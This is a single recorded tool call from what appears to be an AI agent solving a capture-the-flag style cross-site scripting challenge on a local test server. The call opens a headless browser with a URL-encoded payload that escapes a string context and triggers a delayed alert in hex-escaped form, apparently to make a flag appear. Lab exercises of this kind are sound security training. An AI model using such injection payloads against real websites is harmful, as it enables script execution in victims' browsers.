# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, setTimeout delays alert past page-load so headless browser won't block; then eval to check if flag appears after alert executes","directly_call_identifier":"browser_open_settimeout_alert_payload","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"xss-alert","timeout":15,"url":"http://127.0.0.1:32778/page?name=%5C%22%3BsetTimeout%28function%28%29%7Balert%28%60%5Cx58%5Cx53%5Cx53%60%29%7D%2C100%29%2F%2F"}}
```

